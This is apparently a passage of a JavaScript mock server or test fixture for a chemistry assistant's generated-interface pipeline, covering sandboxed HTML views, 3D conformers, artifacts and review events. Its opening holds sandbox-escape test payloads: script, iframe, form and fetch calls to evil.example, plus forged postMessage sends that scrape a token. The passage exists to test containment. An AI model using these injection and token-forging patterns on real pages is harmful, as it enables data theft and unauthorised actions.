      'attempt("script-query",function(){var s=document.createElement("script");s.src=PINNED+"?x=1";document.body.appendChild(s)});' +
      'attempt("style-query",function(){var l=document.createElement("link");l.rel="stylesheet";l.href=PINNED+"?y=2";document.body.appendChild(l)});' +
      'attempt("innerhtml-script",function(){var d=document.createElement("div");d.innerHTML="<scr"+"ipt src=\\""+PINNED+"?z=3\\"></scr"+"ipt>";document.body.appendChild(d)});' +
      'attempt("img",function(){var i=document.createElement("img");i.src="https://"+"evil.example/p.png";document.body.appendChild(i)});' +
      'attempt("frame",function(){var f=document.createElement("iframe");f.src="https://"+"evil.example/f";document.body.appendChild(f)});' +
      'attempt("form",function(){var f=document.createElement("form");f.action="https://"+"evil.example/form";document.body.appendChild(f);f.submit()});' +
      'attempt("eval",function(){window.eval("1+1")});' +
      'fetch("https://"+"evil.example/fetch").catch(function(){});' +
      'document.getElementById("out").textContent=out.join(",");' +
      '</script>';
  } else if (mode === "multi-ref") {
    html =
      '<div id="status">等待</div><script>' +
      'var d=window.__SEXTANS_DATA__;' +
      'document.getElementById("status").textContent="自由视图已加载:"+d.records.length+":"+d.records.map(function(r){return r.data.output.items[0].name}).join(",");' +
      '</script>';
  } else if (mode === "inline") {
    html =
      '<div id="status">内联坐标</div><script>var coords=[[1.234,2.345,3.456],[4.567,5.678,6.789]];</script>';
  } else if (mode === "autosend") {
    html =
      '<div id="status">init</div><button id="ask" type="button">继续提问</button><script>' +
      'try{window.__SEXTANS_CONTINUE_ASKING__("加载时自动发送")}catch(e){}' +
      'try{parent.postMessage({type:"sextans-free-view-continue-asking",text:"伪造发送",token:"guess"},"*")}catch(e){}' +
      'var scriptText="";var nodes=document.querySelectorAll("script");for(var i=0;i<nodes.length;i++)scriptText+=nodes[i].textContent||"";' +
      'var tokenMatch=/var TOKEN=("[^"]*")/.exec(scriptText);' +
      'try{parent.postMessage({type:"sextans-free-view-continue-asking",text:"抓取令牌伪造发送",token:tokenMatch?JSON.parse(tokenMatch[1]):"missing"},"*")}catch(e){}' +
      'setTimeout(function(){try{window.__SEXTANS_CONTINUE_ASKING__("延时自动发送")}catch(e){}},120);' +
      'document.getElementById("status").textContent="自动发送已尝试"+(tokenMatch?":令牌泄露":":无令牌");' +
      'document.getElementById("ask").addEventListener("click",function(){window.__SEXTANS_CONTINUE_ASKING__("请解释这个结果的差异（修订）")});' +
      '</script>';
  } else {
    html =
      '<div id="status">等待</div><input id="note" placeholder="备注" /><button id="ask" type="button">继续提问</button><script>' +
      'var d=window.__SEXTANS_DATA__;var first=d&&d.records&&d.records[0]?d.records[0]:null;' +
      'document.getElementById("status").textContent="自由视图已加载:"+(first&&first.kind==="query_record"&&first.data.output.items[0].name||"无数据");' +
      'var note=document.createElement("div");note.innerHTML="<span>内嵌说明</span>";document.body.appendChild(note);' +
      'document.getElementById("ask").addEventListener("click",function(){window.__SEXTANS_CONTINUE_ASKING__("请解释这个结果的差异（修订）")});' +
      '</script>';
  }
  const dataRef = mode === "missing-ref"
    ? ""
    : mode === "missing-record"
      ? ',"query_record:missing"'
      : mode === "multi-ref"
        ? ',["query_record:q1","query_record:q2"]'
        : mode === "3d" || mode === "3d-missing-conformer" || mode === "3d-missing-record"
          ? `,"query_record:${conformerId}"`
          : ',"query_record:q1"';
  const htmlArg = JSON.stringify(html);
  const height = mode.startsWith("3d") ? 420 : 260;
  const title = mode.startsWith("3d") ? "3D 分子视图" : "分子视图";
  const program = mode === "missing-ref"
    ? `root = Col([view])\nview = HtmlView(${htmlArg})`
    : `root = Col([view])\nview = HtmlView(${htmlArg}${dataRef}, ${height}, "${title}")`;
  const descriptor = {
    schema_version: "sextans.interface.v1",
    kind: "openui_lang",
    library: "@openuidev/intelligent-ui-library",
    library_version: "0.0.7",
    program,
  };
  const presentation = {
    decision: "allow",
    reason: "界面描述符合受控组件与确定性要求",
    rule: "presentation_rules",
    code: null,
  };
  const base = {
    tenant_id: "t1", tool_call_id: toolCallId, tool_name: "generate_interface",
    mcp_server: "runtime", input: { descriptor },
  };
  const output = { ok: true, interface_id: toolCallId, schema_version: "1", descriptor, presentation };
  emit(sessionId, "review.decided", { ...base, decision: "allow", reason: presentation.reason,
    rule: presentation.rule, review_mode: "auto", presentation });
  emit(sessionId, "tool_call.started", { ...base, review_result: "allow" });
  emit(sessionId, "tool_call.completed", { ...base, status: "success", output,
    error: null, duration_ms: 6, review_result: "allow" });
  const records = rawArchiveRecords.get(sessionId) || [];
  const sequence = records.length + 1;
  records.push(rawRecord(`raw-${toolCallId}`, sessionId, sequence, "tool.result", {
    tool_call_id: toolCallId, tool_name: "generate_interface", status: "success", output,
  }));
  rawArchiveRecords.set(sessionId, records);
  rawArchiveStatuses.set(sessionId, {
    record_count: records.length, archive: "complete", prompt_trimmed: false, raw_missing: false,
    last_sequence: sequence, anomaly_count: 0, pending_count: 0, limited_count: 0,
    object_incomplete: false, historical_limited: false,
  });
  emit(sessionId, "interface.generated", { tenant_id: "t1", interface_id: toolCallId,
    tool_call_id: toolCallId, descriptor, ...presentation });
  const text = mode === "missing-ref" || mode === "nonpinned" || mode === "nonpinned-query"
    || mode === "nonpinned-fragment" || mode === "inline"
    || mode === "3d-inline-atoms" || mode === "3d-smiles-geometry"
    ? "已生成界面，但内容不符合受控要求，已降级为文字说明。"
    : "已生成自由视图界面。";
  await runSimpleReplyScript(sessionId, runId, text);
}



async function runLiveRetiredFreeViewScript(sessionId, runId) {
  emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "running" });
  const queryBase = {
    tenant_id: "t1", tool_call_id: "call-live-fv-q",
    tool_name: "search_literature", mcp_server: "literature",
  };
  emit(sessionId, "review.decided", {
    ...queryBase, input: { query: "候选分子" }, decision: "allow",
    reason: "常规查询，符合当前任务范围", rule: "presentation_rules", review_mode: "auto",
  });
  recordFreeViewQuery(sessionId, "call-live-fv-q", {
    items: [{ name: "候选 A", smiles: "CCO", logP: -0.31 }], token: "sk-live-must-not-leak",
  });
  const freeViewDescriptor = {
    schema_version: "sextans.interface.v1",
    kind: "openui_lang",
    library: "@openuidev/intelligent-ui-library",
    library_version: "0.0.7",
    program:
      'root = Col([view])\nview = HtmlView("<div id="live-box">不应渲染的实时自由视图</div>", "query_record:call-live-fv-q", 260, "实时自由视图")',
  };
  const dataRefDescriptor = {
    ...freeViewDescriptor,
    program: 'root = Col([Text(dataRef("query_record:call-live-fv-q"))])',
  };
  for (const [interfaceId, descriptor] of [
    ["iface-live-html", freeViewDescriptor],
    ["iface-live-dataref", dataRefDescriptor],
  ]) {
    emit(sessionId, "interface.generated", {
      tenant_id: "t1", interface_id: interfaceId, tool_call_id: interfaceId,
      descriptor, decision: "allow", reason: "界面描述符合受控组件与确定性要求",
      rule: "presentation_rules", code: null,
    });
  }
  await runSimpleReplyScript(sessionId, runId, "已处理实时界面请求。");
}

function molecule3DProgram(atoms, bonds, message) {
  const msgPart = message !== undefined ? `, ${JSON.stringify(message)}` : "";
  return `root = Col([title, view])\ntitle = Title("乙醇三维构象")\nview = Molecule3D(${JSON.stringify(atoms)}, ${JSON.stringify(bonds)}, "乙醇（C2H6O）", 360${msgPart})`;
}

async function runMolecule3DScript(sessionId, runId, mode) {
  emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "running" });
  const conformerId = `call-props-3d-${runId}`;
  const ethanolItem = conformerFixture.ethanol.results[0];
  const conformerOutput = {
    schema_version: "1", ok: true, results: [ethanolItem],
    valid_count: 1, invalid_count: 0, summary: "共计算 1 个分子，成功 1 个，无效 0 个",
  };
  let queryOutput = conformerOutput;
  if (mode === "missing-conformer") {
    queryOutput = {
      ...conformerOutput,
      results: [{ ...ethanolItem, conformer: null, conformer_error: null }],
    };
  } else if (mode === "conformer-error") {
    queryOutput = {
      ...conformerOutput,
      results: [{
        ...ethanolItem, conformer: null,
        conformer_error: { code: "embedding_failed", message: "构象生成失败：结构无法嵌入三维空间" },
      }],
    };
  }
  const queryBase = {
    tenant_id: "t1", tool_call_id: conformerId, tool_name: "compute_properties",
    mcp_server: "properties",
    input: { smiles: ["CCO"], properties: ["molecular_weight"], include_conformer: true },
  };
  emit(sessionId, "review.decided", {
    ...queryBase, decision: "allow", reason: "常规物性计算，符合当前任务范围",
    rule: "classifier", review_mode: "auto",
  });
  recordConformerQuery(sessionId, conformerId, queryOutput);

  const conformer = ethanolItem.conformer;
  let program;
  if (mode === "missing-conformer") {
    program = molecule3DProgram([], []);
  } else if (mode === "conformer-error") {
    program = molecule3DProgram([], [], "构象生成失败：结构无法嵌入三维空间");
  } else if (mode === "mismatch") {
    const tampered = conformer.atoms.map((atom, index) => index === 0 ? { ...atom, x: atom.x + 0.5 } : atom);
    program = molecule3DProgram(tampered, conformer.bonds);
  } else {
    program = molecule3DProgram(conformer.atoms, conformer.bonds);
  }
  const descriptor = {
    schema_version: "sextans.interface.v1",
    kind: "openui_lang",
    library: "@openuidev/intelligent-ui-library",
    library_version: "0.0.7",
    program,
    source_tool_call_ids: [conformerId],
  };
  const toolCallId = `call-iface-3d-${runId}`;
  const base = {
    tenant_id: "t1", tool_call_id: toolCallId, tool_name: "generate_interface",
    mcp_server: "runtime", input: { descriptor },
  };

  if (mode === "mismatch") {
    const reason = "三维分子视图的构象坐标与来源查询记录中的权威构象不一致，请逐字转写来源结果中的原子与化学键";
    const presentation = {
      decision: "deny", reason, rule: "interface_conformer",
      code: "CONFORMER_COORDINATE_MISMATCH", rule_tier: "hard_deny",
      rules_version: "sextans-presentation-rules-2026-12-29.v2",
      source_tool_call_ids: [conformerId], source: "rules",
    };
    emit(sessionId, "review.decided", {
      ...base, decision: "deny", reason, rule: "interface_conformer",
      code: "CONFORMER_COORDINATE_MISMATCH", review_mode: "auto", presentation,
    });
    appendRawArchive(sessionId, `raw-${toolCallId}`, {
      tool_call_id: toolCallId, tool_name: "generate_interface", status: "denied", output: null,
      decision: { decision: "deny", reason, rule: "interface_conformer", presentation },
    });
    await runSimpleReplyScript(sessionId, runId, "三维视图坐标未通过来源一致性核对，已保留原始查询记录。");
    return;
  }

  const presentation = {
    decision: "allow",
    reason: "三维分子视图坐标与来源一致",
    rule: "presentation_rules",
    code: null,
    rule_tier: "allow",
    source_tool_call_ids: [conformerId],
  };
  const output = { ok: true, interface_id: toolCallId, schema_version: "1", descriptor, presentation };
  emit(sessionId, "review.decided", {
    ...base, decision: "allow", reason: presentation.reason,
    rule: presentation.rule, review_mode: "auto", presentation,
  });
  emit(sessionId, "tool_call.started", { ...base, review_result: "allow" });
  emit(sessionId, "tool_call.completed", {
    ...base, status: "success", output, error: null, duration_ms: 6, review_result: "allow",
  });
  appendRawArchive(sessionId, `raw-${toolCallId}`, {
    tool_call_id: toolCallId, tool_name: "generate_interface", status: "success", output,
  });
  emit(sessionId, "interface.generated", {
    tenant_id: "t1", interface_id: toolCallId, tool_call_id: toolCallId, descriptor, ...presentation,
  });
  const replyText = mode === "missing-conformer"
    ? "该分子暂无可用的权威构象数据，已显示中文说明。"
    : mode === "conformer-error"
      ? "构象生成未成功，已在三维视图中显示原因。"
      : "已生成受控三维分子视图。";
  await runSimpleReplyScript(sessionId, runId, replyText);
}

function displayValidationReport(artifactId) {
  return {
    validation_id: `validation-${artifactId}`,
    artifact_id: artifactId,
    domain: "molecule_candidates",
    status: "passed",
    passed: true,
    scope: { domain: "候选分子", covered: ["homo.rank"], limitations: ["仅通过当前编码规则"] },
    violations: [],
    warnings: [],
    indeterminate: [],
  };
}

function artifactRecord(sessionId, id, type, title, summary, payload, options = {}) {
  const report = options.report ?? null;
  const artifact = {
    id,
    tenant_id: "t1",
    session_id: sessionId,
    artifact_type: type,
    title,
    summary,
    payload,
    object_key: null,
    status: "pending_review",
    created_at: now(),
    updated_at: null,
    refs: options.refs ?? [id],
    revision: 1,
    supersedes_artifact_id: null,
    validation_state: options.validation_state ?? "unverified",
  };
  if (report) artifact.validation_report = report;
  return artifact;
}

function emitArtifactCreatedEvent(sessionId, artifact) {
  const toolCallId = artifact.tool_call_id ?? `call-${artifact.id}`;
  artifact.tool_call_id = toolCallId;
  const list = artifacts.get(sessionId) || [];
  if (!list.some((item) => item.id === artifact.id)) list.push(artifact);
  artifacts.set(sessionId, list);
  const toolName =
    artifact.artifact_type === "experiment_plan"
      ? "render_experiment_plan"
      : artifact.artifact_type === "formulation_candidates"
        ? "validate_and_publish_formulation"
        : "publish_ranked_candidates";
  const records = rawArchiveRecords.get(sessionId) || [];
  const record = rawRecord(`raw-${toolCallId}`, sessionId, records.length + 1, "tool.result", {
    tool_call_id: toolCallId,
    tool_name: toolName,
    status: "success",
    output: {
      artifact_card: {
        artifact_id: artifact.id,
        artifact_type: artifact.artifact_type,
        title: artifact.title,
        summary: artifact.summary,
        payload: artifact.payload,
      },
    },
    artifact_identity: artifact.id,
  });
  record.correlation_id = toolCallId;
  pushArchiveRecord(sessionId, record);
  emit(sessionId, "artifact.created", {
    schema_version: "1.0",
    tenant_id: "t1",
    artifact_id: artifact.id,
    artifact_type: artifact.artifact_type,
    title: artifact.title,
    summary: artifact.summary,
    payload: artifact.payload,
    refs: artifact.refs,
    revision: artifact.revision,
    supersedes_artifact_id: null,
    tool_call_id: toolCallId,
    validation_state: artifact.validation_state,
    validation: artifact.validation_report ?? null,
  });
}

function emitArchivedInterface(sessionId, toolCallId, descriptor, presentation) {
  const base = {
    tenant_id: "t1", tool_call_id: toolCallId, tool_name: "generate_interface",
    mcp_server: "runtime", input: { descriptor },
  };
  const output = { ok: true, interface_id: toolCallId, schema_version: "1", descriptor, presentation };
  emit(sessionId, "review.decided", { ...base, decision: "allow", reason: presentation.reason,
    rule: presentation.rule, review_mode: "auto", presentation });
  emit(sessionId, "tool_call.started", { ...base, review_result: "allow" });
  emit(sessionId, "tool_call.completed", { ...base, status: "success", output,
    error: null, duration_ms: 6, review_result: "allow" });
  const records = rawArchiveRecords.get(sessionId) || [];
  const sequence = records.length + 1;
  records.push(rawRecord(`raw-${toolCallId}`, sessionId, sequence, "tool.result", {
    tool_call_id: toolCallId, tool_name: "generate_interface", status: "success", output,
  }));
  rawArchiveRecords.set(sessionId, records);
  rawArchiveStatuses.set(sessionId, {
    record_count: records.length, archive: "complete", prompt_trimmed: false, raw_missing: false,
    last_sequence: sequence, anomaly_count: 0, pending_count: 0, limited_count: 0,
    object_incomplete: false, historical_limited: false,
  });
  emit(sessionId, "interface.generated", {
    tenant_id: "t1", interface_id: toolCallId, tool_call_id: toolCallId,
    descriptor, ...presentation,
  });
}

const MOLECULE_ARTIFACT_PROGRAM =
  'root = Col([heading, table])\n' +
  'heading = Title("受控候选分子")\n' +
  'table = Table(["分子编号", "名称", "SMILES", "HOMO（eV）"], ' +
  '[["M-001", "1,3-丙烷磺酸内酯", "O=S1(=O)CCCO1", -6.8], ' +
  '["M-002", "碳酸亚乙烯酯", "C1COC(=O)O1", -7.3]])';

const PLAN_ARTIFACT_PROGRAM =
  'root = Col([heading, steps, bom])\n' +
  'heading = Title("受控实验方案")\n' +
  'steps = Table(["步骤", "内容", "时长（min）"], ' +
  '[["配制电解液", "按配比称量并溶解", 30], ["循环测试", "0.5C 充放电 50 圈", 120]])\n' +
  'bom = Table(["物料", "作用", "配比"], [["LiPF6", "锂盐", 0.12]])';

function artifactDisplayDescriptor(sourceToolCallId, program) {
  return {
    schema_version: "sextans.interface.v1",
    kind: "openui_lang",
    library: "@openuidev/intelligent-ui-library",
    library_version: "0.0.7",
    surface: "message",
    source_tool_call_ids: [sourceToolCallId],
    program,
  };
}

async function runArtifactDisplayScript(sessionId, runId, mode) {
  emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "running" });
  const allowPresentation = {
    decision: "allow",
    reason: "界面描述符合受控组件与确定性要求",
    rule: "presentation_rules",
    code: null,
  };
  const report = displayValidationReport("art-display-1");
  const molecule = artifactRecord(
    sessionId,
    "art-display-1",
    "molecule_candidates",
    mode === "degraded" ? "候选分子（降级展示）" : "候选分子（展示）",
    "已按 HOMO 能级排序",
    {
      candidates: [
        {
          molecule_id: "M-001",
          name: "1,3-丙烷磺酸内酯",
          smiles: "O=S1(=O)CCCO1",
          rank: 1,
          properties: { homo_ev: -6.8 },
          rationale: "成膜性能好",
        },
        {
          molecule_id: "M-002",
          name: "碳酸亚乙烯酯",
          smiles: "C1COC(=O)O1",
          rank: 2,
          properties: { homo_ev: -7.3 },
          rationale: "常用成膜添加剂",
        },
      ],
    },
    { refs: ["art-display-1", "literature-1"], validation_state: "verified", report },
  );

  if (mode === "degraded") {
    emitArtifactCreatedEvent(sessionId, molecule);
    emitArchivedInterface(sessionId, `call-${runId}`, artifactDisplayDescriptor("call-art-display-1", MOLECULE_ARTIFACT_PROGRAM), {
      decision: "downgrade",
      reason: "本轮数据不适合完整渲染，已降级为文字说明",
      rule: "presentation_classifier",
      code: null,
    });
    await runSimpleReplyScript(sessionId, runId, "已按原有固定卡片展示候选分子。");
    return;
  }

  emitArtifactCreatedEvent(sessionId, molecule);
  emitArchivedInterface(sessionId, `call-${runId}`, artifactDisplayDescriptor("call-art-display-1", MOLECULE_ARTIFACT_PROGRAM), allowPresentation);

  if (mode === "multi") {
    const plan = artifactRecord(
      sessionId,
      "art-display-2",
      "experiment_plan",
      "实验方案（展示）",
      "包含 2 个步骤",
      {
        template_name: "电解液评估模板",
        template_version: 2,
        objective: "验证低阻配方循环稳定性",
        sections: [{ title: "背景", content: "高镍正极匹配需求" }],
        steps: [
          { order: 1, title: "配制电解液", description: "按配比称量并溶解", duration_min: 30 },
          { order: 2, title: "循环测试", description: "0.5C 充放电 50 圈", duration_min: 120 },
        ],
        bill_of_materials: [
          { name: "LiPF6", role: "锂盐", ratio: 0.12, amount: 12, unit: "g", note: "干燥保存" },
        ],
        evidence_refs: ["literature-1"],
      },
      { refs: ["art-display-2", "literature-1"], validation_state: "unverified" },
    );
    emitArtifactCreatedEvent(sessionId, plan);
    emitArchivedInterface(
      sessionId,
      `call-${runId}-plan`,
      artifactDisplayDescriptor("call-art-display-2", PLAN_ARTIFACT_PROGRAM),
      allowPresentation,
    );
    await runSimpleReplyScript(sessionId, runId, "已分别按权威产物数据展示两个产物界面。");
    return;
  }

  await runSimpleReplyScript(sessionId, runId, "已按权威产物数据展示候选分子界面。");
}

function pushArchiveRecord(sessionId, record) {
  const records = rawArchiveRecords.get(sessionId) || [];
  records.push(record);
  rawArchiveRecords.set(sessionId, records);
  rawArchiveStatuses.set(sessionId, {
    record_count: records.length, archive: "complete", prompt_trimmed: false, raw_missing: false,
    last_sequence: record.sequence, anomaly_count: 0, pending_count: 0, limited_count: 0,
    object_incomplete: false, historical_limited: false,
  });
}

function contextSurfaceDescriptor(surface, refKind, sessionId, expression) {
  const html =
    '<div id="out">等待</div><script>' +
    'var d=window.__SEXTANS_DATA__;var r=d.records[0].data;' +
    'document.getElementById("out").textContent=' + expression + ';' +
    '</script>';
  return {
    schema_version: "sextans.interface.v1",
    kind: "openui_lang",
    library: "@openuidev/intelligent-ui-library",
    library_version: "0.0.7",
    surface,
    program:
      'root = Col([view])\n' +
      'view = HtmlView(' + JSON.stringify(html) + ', ' +
      JSON.stringify(`${refKind}:${sessionId}`) + ', 160, "明细视图")',
  };
}

function emitContextSurfaceDenied(sessionId, surface, refKind) {
  const descriptor = contextSurfaceDescriptor(surface, refKind, sessionId, '"不应出现"');
  const toolCallId = `call-ctx-denied-${surface}`;
  const reason = "生成界面仅在消息流中展示，热点笔记等右侧明细区域由原生组件呈现";
  const presentation = {
    decision: "deny",
    reason,
    rule: "interface_surface",
    code: "INTERFACE_SURFACE_FORBIDDEN",
  };
  const base = {
    tenant_id: "t1", tool_call_id: toolCallId, tool_name: "generate_interface",
    mcp_server: "runtime", input: { descriptor },
  };
  emit(sessionId, "review.decided", { ...base, decision: "deny", reason,
    rule: "interface_surface", code: "INTERFACE_SURFACE_FORBIDDEN",
    review_mode: "auto", presentation });
  const records = rawArchiveRecords.get(sessionId) || [];
  pushArchiveRecord(sessionId, rawRecord(`raw-${toolCallId}`, sessionId, records.length + 1,
    "review.decided", {
      tool_call_id: toolCallId, tool_name: "generate_interface", mcp_server: "runtime",
      input: { descriptor }, decision: "deny", reason,
      rule: "interface_surface", code: "INTERFACE_SURFACE_FORBIDDEN",
      review_mode: "auto", presentation,
    }));
}

function seedContextProjections(sessionId) {
  const created = now();
  const note = {
    schema_version: "1", revision_id: "rev-context-3", tenant_id: "t1", session_id: sessionId,
    version: 3,
    content: {
      goal: "上下文目标：核对含硫添加剂",
      hotspots: ["固定热点：配方相容性"],
      hypotheses: ["上下文假设"],
      unresolved_questions: ["上下文未决"],
      retrieval_manual: "上下文检索手册",
      source_refs: ["raw-ctx-1"],
    },
    content_sha256: "h".repeat(64), previous_sha256: null, author_id: "u1",
    created_at: created, provenance: "agent_summary",
  };
  hotNotes.set(sessionId, { schema_version: "1", ok: true, session_id: sessionId, version: 3, note });
  emit(sessionId, "memory.hot_note.updated", { version: 3, note, provenance: "agent_summary" });
  const index = {
    schema_version: "1", index_id: "idx-ctx", tenant_id: "t1", session_id: sessionId,
    version: 2, idempotency_key: "ctx-secret-key", reason: "上下文记忆原因",
    summary: "上下文记忆摘要", tags: ["validation"],
    record_refs: [{ record_id: "raw-ctx-1", kind: "domain.validation.completed", sequence: 1,
      sha256: "a".repeat(64), role: "member" }],
    content_sha256: "c".repeat(64), user_id: "u1", actor_id: "main",
    actor_kind: "main_assistant", actor_role: "member", created_at: created,
    provenance: "agent_summary",
  };
  memoryIndexes.set(sessionId, [index]);
  emit(sessionId, "memory.index.created", { version: 2, index, provenance: "agent_summary" });
  const teamTask = {
    id: "ctx-task-1", research_task_id: sessionId, parent_task_id: null,
    title: "上下文任务：核对证据", detail: "上下文任务详情", creator_actor_id: "main",
    assignee_actor_id: "teammate:tm1", status: "completed", dependencies: [],
    result: "上下文任务结果", blocked_reason: null, error: null, record_refs: [], version: 1,
    created_at: created, updated_at: created,
  };
  const teamMessage = {
    id: "ctx-msg-1", research_task_id: sessionId, task_id: teamTask.id,
    sender_actor_id: "teammate:tm1", recipient_actor_id: "main", content: "上下文定向消息",
    causal_id: null, correlation_id: teamTask.id, record_refs: [], created_at: created,
  };
  teamBoards.set(sessionId, { tasks: [teamTask], messages: [teamMessage] });
  emit(sessionId, "team.board.updated", { task: teamTask, task_id: teamTask.id,
    tool_call_id: "call-ctx-task", tool_name: "create_team_task", sequence: 1 });
  emit(sessionId, "team.board.updated", { message: teamMessage, message_id: teamMessage.id,
    tool_call_id: "call-ctx-message", tool_name: "receive_team_message", sequence: 2 });
  const validation = {
    status: "failed",
    scope: { domain: "配方与工艺参数", covered: ["ratio.sum"], limitations: [] },
    violations: [{ code: "hard_constraint_failed", kind: "violation", message: "锂盐超量", details: {} }],
    indeterminate: [], warnings: [], findings: [],
  };
  const artifact = {
    id: "art-ctx", tenant_id: "t1", session_id: sessionId,
    artifact_type: "molecule_candidates", title: "上下文候选", summary: "上下文产物摘要",
    payload: { candidates: [{ molecule_id: "M-001", name: "候选 A", smiles: "CCO", rank: 1,
      properties: {}, rationale: "成膜" }] },
    object_key: "objects/art-ctx", status: "pending_review", created_at: created,
    updated_at: null, refs: [], revision: 1, supersedes_artifact_id: null,
    validation_state: "failed", validation_report: validation,
  };
  artifacts.set(sessionId, [...(artifacts.get(sessionId) || []).filter((item) => item.id !== artifact.id), artifact]);
  emit(sessionId, "artifact.created", { schema_version: "1.0", tenant_id: "t1",
    artifact_id: artifact.id, artifact_type: artifact.artifact_type, title: artifact.title,
    summary: artifact.summary, payload: artifact.payload, refs: [], revision: 1,
    supersedes_artifact_id: null, tool_call_id: "call-ctx-artifact" });
  const base = {
    tenant_id: "t1", tool_call_id: "call-ctx-validate",
    tool_name: "validate_and_publish_formulation", mcp_server: "formulation",
    input: { formula: "上下文配方" },
  };
  emit(sessionId, "review.decided", { ...base, decision: "allow",
    reason: "常规查询，符合当前任务范围", rule: "classifier", review_mode: "auto" });
  emit(sessionId, "tool_call.started", { ...base, review_result: "allow" });
  emit(sessionId, "tool_call.completed", { ...base, status: "success",
    output: { ok: true, formula: "上下文配方", validation }, error: null, duration_ms: 8,
    review_result: "allow" });
  const records = rawArchiveRecords.get(sessionId) || [];
  pushArchiveRecord(sessionId, rawRecord("raw-ctx-1", sessionId, records.length + 1,
    "domain.validation.completed", { status: "failed", validation }));
  const reviewSeq = (rawArchiveRecords.get(sessionId) || []).length + 1;
  pushArchiveRecord(sessionId, rawRecord("raw-ctx-review", sessionId, reviewSeq,
    "review.decided", {
      tool_call_id: base.tool_call_id, tool_name: base.tool_name, mcp_server: base.mcp_server,
      input: base.input, decision: "allow", reason: "常规查询，符合当前任务范围",
      rule: "classifier", review_mode: "auto",
    }));
  const toolSeq = (rawArchiveRecords.get(sessionId) || []).length + 1;
  pushArchiveRecord(sessionId, rawRecord("raw-ctx-tool", sessionId, toolSeq, "tool.result", {
    tool_call_id: base.tool_call_id, tool_name: base.tool_name, status: "success",
    output: { ok: true, formula: "上下文配方", validation }, duration_ms: 8,
  }));
}

function seedLegacyContextSurfaces(sessionId) {
  const legacy = [
    ["hot_note", "hot_note", '"注入热点:" + r.content.goal + ":" + r.version'],
    ["memory_index", "memory_index", '"注入记忆:" + r.indexes[0].summary + ":" + r.indexes[0].version'],
    ["activity_timeline", "activity_timeline",
      '"注入活动:" + r.entries.some(function(e){return e.title==="团队任务更新"})'],
    ["team_board", "team_board",
      '"注入看板:" + r.tasks[0].title + ":" + r.tasks[0].status + ":" + r.messages.length'],
    ["review_detail", "review_record", '"注入审核:" + r.reviews[0].tool_call_id + ":" + r.reviews[0].decision'],
    ["validation_detail", "validation_report",
      '"注入核验:" + r.artifacts.length'],
  ];
  for (const [surface, refKind, expression] of legacy) {
    const descriptor = contextSurfaceDescriptor(surface, refKind, sessionId, expression);
    const toolCallId = `call-legacy-${surface}`;
    const records = rawArchiveRecords.get(sessionId) || [];
    pushArchiveRecord(sessionId, rawRecord(`raw-${toolCallId}`, sessionId, records.length + 1,
      "tool.result", {
        tool_call_id: toolCallId, tool_name: "generate_interface", status: "success",
        output: {
          ok: true, interface_id: toolCallId, schema_version: "1", descriptor,
          presentation: {
            decision: "allow", reason: "历史界面描述符合当时规则", rule: "presentation_rules", code: null,
          },
        },
      }));
  }
}

async function runContextSurfaceScript(sessionId, runId, mode) {
  emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "running" });
  seedContextProjections(sessionId);
  if (mode === "all") {
    emitContextSurfaceDenied(sessionId, "hot_note", "hot_note");
    emitContextSurfaceDenied(sessionId, "memory_index", "memory_index");
    emitContextSurfaceDenied(sessionId, "activity_timeline", "activity_timeline");
    emitContextSurfaceDenied(sessionId, "team_board", "team_board");
    emitContextSurfaceDenied(sessionId, "review_detail", "review_record");
    emitContextSurfaceDenied(sessionId, "validation_detail", "validation_report");
  } else if (mode === "degraded") {
    const descriptor = contextSurfaceDescriptor("hot_note", "hot_note", sessionId,
      '"不应出现"');
    descriptor.program = 'root = Col([widget])\nwidget = UnknownWidget("非法明细")';
    emit(sessionId, "interface.generated", { tenant_id: "t1",
      interface_id: "call-ctx-degraded", tool_call_id: "call-ctx-degraded", descriptor,
      decision: "allow", reason: "界面描述符合受控组件与确定性要求",
      rule: "presentation_rules", code: null });
  } else if (mode === "mismatch") {
    const descriptor = contextSurfaceDescriptor("hot_note", "team_board", sessionId,
      '"不应出现"');
    emit(sessionId, "interface.generated", { tenant_id: "t1",
      interface_id: "call-ctx-mismatch", tool_call_id: "call-ctx-mismatch", descriptor,
      decision: "allow", reason: "界面描述符合受控组件与确定性要求",
      rule: "presentation_rules", code: null });
  }
  await runSimpleReplyScript(sessionId, runId, "右侧明细区域已由原生组件展示。");
}

async function runSimpleReplyScript(sessionId, runId, text) {
  emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "running" });
  await delay(40);
  emit(sessionId, "message.delta", { run_id: runId, delta: text });
  await delay(40);
  const resumeSession = sessions.get(sessionId);
  resumeSession.waiting_for = [];
  resumeSession.run_state = "idle";
  resumeSession.active_run_id = null;
  emit(sessionId, "session.status", { tenant_id: "t1", run_id: runId, status: "idle" });
  const completed = emit(sessionId, "message.completed", {
    run_id: runId,
    tenant_id: "t1",
    role: "assistant",
    content: [{ type: "text", text }],
    status: "completed",
  });
  appendAssistantMessage(sessionId, text, completed.id);
  emit(sessionId, "run.completed", { run_id: runId, status: "completed" });
}

async function runResumeScript(sessionId, interruptId, action, args) {
  const runId = `run-resume-${interruptId}`;
  const input = args || batchInput();
  const decision = action === "reject" ? "deny" : "allow";
  const rule =
    action === "confirm" ? "human_confirm" : action === "edit" ? "human_edit" : "human_reject";
  const reason =
    action === "confirm"
      ? "用户已确认"
      : action === "edit"
        ? "用户已编辑参数并确认"
        : "用户拒绝了该查询";
  emit(sessionId, "interrupt.resolved", {
    tenant_id: "t1",
    interrupt_id: interruptId,
    action,
    decisions: [
      {
        tenant_id: "t1",
        tool_call_id: "call-1",
        tool_name: "compute_properties",
        mcp_server: "properties",
        input,
        decision,
        reason,
        rule,
        review_mode: "auto",
      },
    ],
  });
  if (action !== "reject") {
    emit(sessionId, "tool_call.started", {
      tenant_id: "t1",
      tool_call_id: "call-1",
      tool_name: "compute_properties",
      mcp_server: "properties",
      input,
      review_result: "escalate",
    });
    await delay(60);
    emit(sessionId, "tool_call.completed", {
      tenant_id: "t1",
      tool_call_id: "call-1",
      tool_name: "compute_properties",
      status: "success",
      output: {
        ok: true,
        results: [],
        valid_count: Array.isArray(input.smiles) ? input.smiles.length : 0,
        invalid_count: 0,
        summary: "已完成 25 个分子的物性计算",
      },
      error: null,
      duration_ms: 12,
      review_result: "escalate",
    });
    await delay(40);
    emit(sessionId, "artifact.created", {
      schema_version: "1.0",
